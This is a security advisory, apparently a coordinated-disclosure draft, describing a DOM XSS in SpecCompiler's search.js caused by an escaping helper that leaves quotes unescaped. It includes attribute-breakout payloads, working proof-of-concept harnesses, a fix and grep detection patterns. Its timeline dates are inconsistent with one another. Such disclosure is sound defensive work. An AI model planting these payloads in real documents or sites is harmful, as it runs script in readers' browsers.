# Security Advisory — Client-side DOM XSS in the search UI (`search.js`) in SpecCompiler

![CWE-79](https://img.shields.io/badge/CWE--79-555555?style=flat-square) ![DOM_XSS](https://img.shields.io/badge/DOM_XSS-orange?style=flat-square) ![Severity Medium](https://img.shields.io/badge/SEVERITY-Medium-orange?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** Medium
> **CVSS:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
> **CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
> **Status:** Draft — reported to the maintainer on 12/19/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

The generated HTML web app builds its search result markup in the browser by string concatenation and assigns the result to `innerHTML`. The helper `escapeHtml` (`search.js:682-686`) escapes `&`, `<`, and `>` by round-tripping a string through `textContent` and reading back `innerHTML`, but it does not escape double or single quotes. The escaped values are placed inside double-quoted HTML attributes — `data-doc`/`data-id` at `search.js:287` and the `<option value="…">` elements at `search.js:479`, `484`, and `494`. A value that contains a double quote therefore breaks out of the attribute and can introduce an event handler that runs when the result is rendered. The `data-id` value is `item.identifier`, which the search index fills with `COALESCE(anchor, label, …)` for float records that are not slugified; the grouped document key (`data-doc`) derives from the output filename in `project.yaml`. The breakout was reproduced with the real `escapeHtml` logic, so the issue is a client-side DOM XSS in the shipped web app.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `search.js` code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `models/default/html/js/search.js` (`escapeHtml`, attribute interpolation), fed by the embedded search index (`fts_floats`, `COALESCE(anchor, label, …)`)
- **Access vector:** network — the generated HTML/web app is served to and opened by a victim; the payload is embedded at build time from an untrusted document
- **Unaffected:** not assessed

## 3. Vulnerability description

The search UI assembles result rows as strings and injects them with `innerHTML`. Attribute values are escaped through `escapeHtml`, which sets `div.textContent = str` and returns `div.innerHTML`. That round-trip encodes `&`, `<`, and `>`, but leaves `"` and `'` untouched. Because the escaped value is then concatenated inside a double-quoted attribute (`data-doc="…"`, `data-id="…"`) or an `<option value="…">`, an embedded double quote terminates the attribute early and the remaining text is parsed as new markup — allowing an event handler such as `onmouseover="alert(document.domain)"` to be attached to the rendered `.search-result-item`. The value that reaches `data-id` is `item.identifier`, produced by the search index as `COALESCE(anchor, label, …)` for float records, and float labels/anchors are not slugified; the spec identifier used for `data-doc` and the filter lists derives from the per-spec output filename.

This is the client-side member of the same "unescaped user text reaches the generated page" family (advisories `06` caption, `07` label/anchor, `08` raw HTML); it shares the **un-slugified float label** root cause with `07` (the `data-id` value is the float anchor/label). Unlike the others, the sink and fix are in **shipped JavaScript** (`search.js`), not in the Lua HTML filter, so for a CNA submission this is a reasonable candidate for its **own CVE** (distinct component and fix), even if `06`/`07`/`08`/`11` are consolidated.

Verified in the source: `app.js` (`escapeHtml` at app.js:436) and `inspector.js` (inspector.js:754) **do** escape `"` (`&quot;`), so `search.js` is the inconsistent outlier — the project already knows to escape quotes elsewhere. The complete fix is twofold: make `search.js`'s `escapeHtml` quote-safe **and** slugify the float anchor/label (`07`), since fixing only one leaves the other path exposed (the option-value sinks at 479/484/494 are independent of the label).

### Required conditions

- **Authentication:** none for the victim viewing the generated site.
- **Privilege:** none.
- **Access vector:** network — the generated web app/page is opened by the victim.
- **User interaction:** required — the victim opens the generated site and performs a search (or opens the filter lists) so the affected result is rendered.
- **Configuration:** an HTML output (default) generated from an untrusted document that contains a float whose `label`/`anchor` (or an output filename yielding `spec_id`) contains a double quote.

## 4. Impact

### Impact on confidentiality

Low. Script running in the victim's browser can read data accessible to the generated page and its origin.

### Impact on integrity

Low. Script can modify the page content presented to the victim.

### Impact on availability

None directly.

The scope is changed (`S:C`) because script executes in the victim's browser context (the documentation site's origin) rather than in the build environment.

## 5. Classification

### CVSS

- **CVSS 3.1:** 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
  - `AV:N` — the generated page is delivered over the network and viewed in a browser.
  - `AC:L` — a single crafted label/anchor or output filename is sufficient.
  - `PR:N` — no privileges.
  - `UI:R` — the victim must open the page and trigger the search view that renders the result.
  - `S:C` — script executes in the victim's browser context.
  - `C:L/I:L/A:N` — limited confidentiality and integrity impact, no direct availability impact.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')

### CAPEC

- CAPEC-588 — DOM-Based XSS

## 6. Exploitation scenario

1. The attacker prepares a Markdown document containing a float whose `label`/`anchor` contains a double quote and an attribute-breaking payload (for example a float label with a `"` and an `onmouseover` handler; the end-to-end app variant uses a no-space payload such as `x"><img src=x onerror=alert(1)>`).
2. The document is included in a project that generates an HTML output.
3. The victim builds the project; the label is stored not-slugified and used as `item.identifier` in the embedded search index.
4. The victim (or any reader of the generated documentation) opens the site and runs a search that renders the affected result.
5. The injected handler executes in the reader's browser when the result is interacted with.

## 7. Technical evidence

### Affected component (file:line)

- `models/default/html/js/search.js:682-686` (`escapeHtml`) — `textContent` → `innerHTML`, escapes `&`, `<`, `>` but not quotes.
- `models/default/html/js/search.js:287` — `data-doc`/`data-id` built by string concatenation into a double-quoted attribute.
- `models/default/html/js/search.js:479`/`484`/`494` — `<option value="…">` elements built the same way.

### Vulnerable code

`models/default/html/js/search.js:682-686` at commit `5a3129f0`:

```js
  function escapeHtml(str) {
    var div = document.createElement('div');
    div.textContent = str;
    return div.innerHTML;
  }
```

`models/default/html/js/search.js:287`:

```js
        html += '<div class="search-result-item" data-doc="' + escapeHtml(item.spec_id) + '" data-id="' + escapeHtml(item.identifier) + '">';
```

`models/default/html/js/search.js:479`/`484`/`494` (excerpt):

```js
      specOptions.push('<option value="' + escapeHtml(s) + '"' + (filters.spec === s ? ' selected' : '') + '>' + escapeHtml(s.toUpperCase()) + '</option>');
      ...
      typeOptions.push('<option value="' + escapeHtml(t) + '"' + (filters.type === t ? ' selected' : '') + '>' + escapeHtml(t.toUpperCase()) + '</option>');
      ...
      attrOptions.push('<option value="' + escapeHtml(a) + '"' + (filters.attr === a ? ' selected' : '') + '>' + escapeHtml(a) + '</option>');
```

The search index returns the identifier as the un-slugified anchor/label:

```sql
-- search.js:207
COALESCE(sf.anchor, sf.label, fts_floats.identifier) AS identifier
```

### Observed result

The breakout reproduced with the real `escapeHtml` logic places the injected handler outside the attribute:

```html
<div class="search-result-item" data-doc="srs" data-id="" onmouseover="alert('POCSAN')" x="">
```

An `item.identifier` of `" onmouseover="alert('POCSAN')" x="` closes `data-id`, and the injected `onmouseover` handler executes when the rendered result is hovered.

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-10-search-breakout.png" alt="attribute breakout in the rendered search result (Node harness)" width="320"></td>
    <td><img src="images/poc-10-search-alert.png" alt="JavaScript alert executing in the browser on hover (manual)" width="320"></td>
    <td><img src="images/poc-10-search-alert-script.png" alt="JavaScript alert executing on hover when run via the packaged poc.sh" width="320"></td>
  </tr>
  <tr>
    <td align="center">Quote breaks out of <code>data-id</code> in the search result (step 1)</td>
    <td align="center">Injected handler executes on hover (step 2, manual)</td>
    <td align="center">Same execution via the packaged <code>poc.sh</code> run (step 2, script)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. The PoC is **client-side**: it uses the real `escapeHtml` logic from `search.js` to prove the breakout, without needing the full build.

> Before you start: this is a Linux/macOS `bash` walkthrough. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-10-search-breakout.png` | Step 1 (the rendered markup with the `data-id` breakout, Node harness) |
| `images/poc-10-search-alert.png` | Step 2 (the browser executing the injected handler on hover, opened manually) |
| `images/poc-10-search-alert-script.png` | Step 2 via the packaged `poc.sh` (the runner opens the harness; hover fires the alert) |

A packaged runner (`poc.sh`) performs all of the steps below (use `NO_OPEN=1` to skip opening the browser).

### Step 0 — Tools and environment

```bash
firefox --version | head -1
node -v        # optional; used by the deterministic harness
```

**Expected result:** a browser and (optionally) Node are available.

### Step 1 — Deterministic breakout (Node, real `escapeHtml`)

```bash
mkdir -p "$HOME/xss-domxss-poc/fb" && cd "$HOME/xss-domxss-poc/fb"

cat > sc10.js <<'JS'
// real search.js:682-686 (escapeHtml): textContent -> innerHTML, escapes & < >, NOT quotes
function escapeHtml(str) {
  return String(str).replace(/&/g,'&amp;').replace(/\u00a0/g,'&nbsp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}
const esc = escapeHtml;
// item.identifier = COALESCE(anchor,label,...) — float label NOT slugified
const payload = '" onmouseover="alert(\'POCSAN\')" x="';
const html = '<div class="search-result-item" data-doc="' + esc('srs') + '" data-id="' + esc(payload) + '">';
console.log('rendered =', html);
console.log('=> broke out of data-id and injected onmouseover (DOM XSS).');
JS

node sc10.js
```

**Expected result:**
```text
rendered = <div class="search-result-item" data-doc="srs" data-id="" onmouseover="alert('POCSAN')" x="">
```

> **Screenshot 1 (`images/poc-10-search-breakout.png`):** this output (the `data-id="" onmouseover=...` breakout). If Node is unavailable, inspect the element rendered in step 2 with the browser devtools instead.

### Step 2 — Browser proof (hover → alert)

```bash
cat > domxss.html <<'HTML'
<!doctype html>
<html><head><meta charset="utf-8"><title>DOM XSS PoC (search.js escapeHtml)</title></head>
<body style="font-family:sans-serif">
<h3>Hover the result below &rarr; fires alert('POCSAN')</h3>
<div id="results"></div>
<script>
  // real search.js:682-686
  function escapeHtml(str) { var div = document.createElement('div'); div.textContent = str; return div.innerHTML; }
  // search.js:287 — data-id = escapeHtml(item.identifier)
  var item = { spec_id: 'srs', identifier: '" onmouseover="alert(\'POCSAN\')" x="' };
  var html = '<div class="search-result-item" data-doc="' + escapeHtml(item.spec_id) +
             '" data-id="' + escapeHtml(item.identifier) + '">resultado (hover)</div>';
  document.getElementById('results').innerHTML = html;
</script>
</body></html>
HTML

firefox domxss.html   # or: python3 -m http.server 8000  and open http://localhost:8000/domxss.html
```

**Expected result:** hovering the rendered result fires `alert('POCSAN')`.

> **Screenshot 2 (`images/poc-10-search-alert.png`):** the browser showing the `alert('POCSAN')` on hover (opened manually). Use devtools → *Inspect* on the element to also show the broken `data-id="" onmouseover=...` attribute.
>
> **Screenshot 3 (`images/poc-10-search-alert-script.png`):** the same hover → `alert` when the harness is opened by the packaged `poc.sh` runner (the script uses the marker `Poc-San-Script`, so the dialog shows `Poc-San-Script`).

### Step 3 — Verify the fix (optional)

```bash
node - <<'JS'
const vuln = s => String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
const safe = s => String(s==null?'':s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#39;');
const p = '" onmouseover="alert(1)" x="';
console.log("vuln:", '<div data-id="' + vuln(p) + '">');
console.log("safe:", '<div data-id="' + safe(p) + '">');
console.log((/data-id="[^"]*"[^ >]*on/.test('<div data-id="' + safe(p) + '">')) ? "[FAIL] still breaks out" : "[PASS] breakout neutralized");
JS
```

**Expected result:**
```text
vuln: <div data-id="" onmouseover="alert(1)" x="">
safe: <div data-id="&quot; onmouseover=&quot;alert(1)&quot; x=&quot;">
[PASS] breakout neutralized
```

### Step 4 — Cleanup

```bash
rm -rf "$HOME/xss-domxss-poc"
```

**Expected result:** no output.

### Notes and limitations

- This is a **client-side** issue; the browser step (step 2) is the end-to-end proof, and step 1 is the deterministic, tool-independent reproduction.
- End-to-end through the generated app also requires the embedded SQLite WASM (`$SPECCOMPILER_DIST/vendor/sqlite/wasm/`) so the search runs; the harness above does not depend on it.
- The float **label** cannot contain spaces (Pandoc splits the fence info string on spaces), so the end-to-end app variant uses a no-space payload such as `x"><img src=x onerror=alert(1)>`.
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with a float whose `label`/`anchor` (or an output filename that sets `spec_id`) contains a double quote and a payload.
2. Run the build (or `poc.sh`) / run the client-side harness.
3. Open the generated web app and run a search / open the filter lists so the affected result is rendered.
4. Observe the injected attribute and handler in the rendered markup.

## 10. Mitigation

- Escape quotes (`"` and `'`) in addition to `&`, `<`, and `>` in `escapeHtml`, or assign attribute values with `setAttribute`/DOM APIs instead of string concatenation.
- Slugify float anchors and labels consistently so identifiers never contain quotes (several other scripts, such as `app.js` and `inspector.js`, already escape quotes).
- Keep dynamic values out of raw `innerHTML` string assembly.

## 11. Fix

Recommended change: make the escaping helper attribute-safe.

```js
  function escapeHtml(str) {
    return String(str == null ? '' : str)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#39;');
  }
```

> Note: `app.js` and `inspector.js` already implement a quote-safe `escapeHtml`; `search.js` is the outlier and should be brought in line (ideally by sharing one helper).

### Implemented change

[to be completed]

## 12. Detection and indicators

- Float labels/anchors or output filenames containing `"` or `'`.
- Generated search markup containing an unescaped quote inside `data-doc="…"`, `data-id="…"`, or `<option value="…">`.
- HTML attributes ending early with a following `on*=` handler in the search result template.

### Example log search

```bash
# Flag quotes in float labels/anchors that feed the search index
grep -rnE 'label *= *"[^"]*"' --include=*.md . 2>/dev/null
# Flag attribute breakouts in the generated search markup
grep -rnE 'data-(doc|id)="[^"]*"[^ >]+on[a-z]+=' build/www 2>/dev/null
```

## 13. Disclosure timeline

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/18/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Channel used:** email
- **Date of first notification:** 12/19/2026
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): https://cwe.mitre.org/data/definitions/79.html
- CAPEC-588 — DOM-Based XSS: https://capec.mitre.org/data/definitions/588.html
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com
